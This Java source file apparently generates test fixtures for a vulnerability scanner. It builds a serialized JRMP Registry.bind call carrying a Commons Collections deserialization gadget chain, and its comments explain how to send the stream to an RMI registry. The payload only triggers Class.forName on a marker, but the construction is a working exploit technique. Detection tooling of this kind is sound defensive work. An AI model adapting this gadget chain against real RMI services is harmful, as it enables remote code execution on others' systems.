// Builds the JRMP Call (0x50) serialization stream used by
// tests/vulnerabilities/java-rmi/rmi-registry-commons-collections-deserialization-rce.yaml:
// Registry.bind("noctis", HashSet{TiedMapEntry(LazyMap(ChainedTransformer[
//   ConstantTransformer(Class.class), InvokerTransformer("forName", [String], [<marker>])]))})
// written like RMI's MarshalOutputStream (a null codebase annotation after each class
// descriptor). Deserializing it only calls Class.forName(<marker>). Prints hex.
//   javac -cp commons-collections-3.1.jar GenRmiCall.java Reg.java
//   java -cp .:commons-collections-3.1.jar GenRmiCall NoctisXXXXXXXXXXXX > call.hex
// To get the reply bodies embedded in ../server.py, run Reg (a bare registry) on JDK 21:
//   vuln:    java -Dsun.rmi.registry.registryFilter='*' -cp .:commons-collections-3.1.jar Reg 21099
//   filter:  java -cp .:commons-collections-3.1.jar Reg 21100
//   cc322:   java -Dsun.rmi.registry.registryFilter='*' -cp .:commons-collections-3.2.2.jar Reg 21101
// then send "JRMI" 00 02 4b, read the 0x4e ack, send 0009 "127.0.0.2" 00000000 50 <call.hex>
// and save everything the registry answers. Not part of the image.
import org.apache.commons.collections.*;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.map.LazyMap;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import java.io.*; import java.util.*; import java.lang.reflect.*;
public class GenRmiCall {
  static class MOS extends ObjectOutputStream {
    MOS(OutputStream o) throws IOException { super(o); }
    protected void annotateClass(Class<?> c) throws IOException { writeObject(null); }
    protected void annotateProxyClass(Class<?> c) throws IOException { writeObject(null); }
  }
  public static void main(String[] a) throws Exception {
    String marker = a[0];
    Transformer[] real = new Transformer[]{
      new ConstantTransformer(Class.class),
      new InvokerTransformer("forName", new Class[]{String.class}, new Object[]{marker})};
    ChainedTransformer chain = new ChainedTransformer(new Transformer[]{new ConstantTransformer(1)});
    Map lazy = LazyMap.decorate(new HashMap(), chain);
    TiedMapEntry tme = new TiedMapEntry(lazy, "noctis");
    HashSet set = new HashSet(1); set.add(tme); lazy.remove("noctis");
    Field f = ChainedTransformer.class.getDeclaredField("iTransformers");
    f.setAccessible(true); f.set(chain, real);
    ByteArrayOutputStream bo = new ByteArrayOutputStream();
    MOS o = new MOS(bo);
    o.writeLong(0); o.writeInt(0); o.writeLong(0); o.writeShort(0); // ObjID REGISTRY_ID
    o.writeInt(0); o.writeLong(0x44154dc9d4e63bdfL);               // op 0 (bind), interface hash
    o.writeObject("noctis"); o.writeObject(set); o.flush();
    StringBuilder sb = new StringBuilder();
    for (byte b : bo.toByteArray()) sb.append(String.format("%02x", b));
    System.out.println(sb);
  }
}
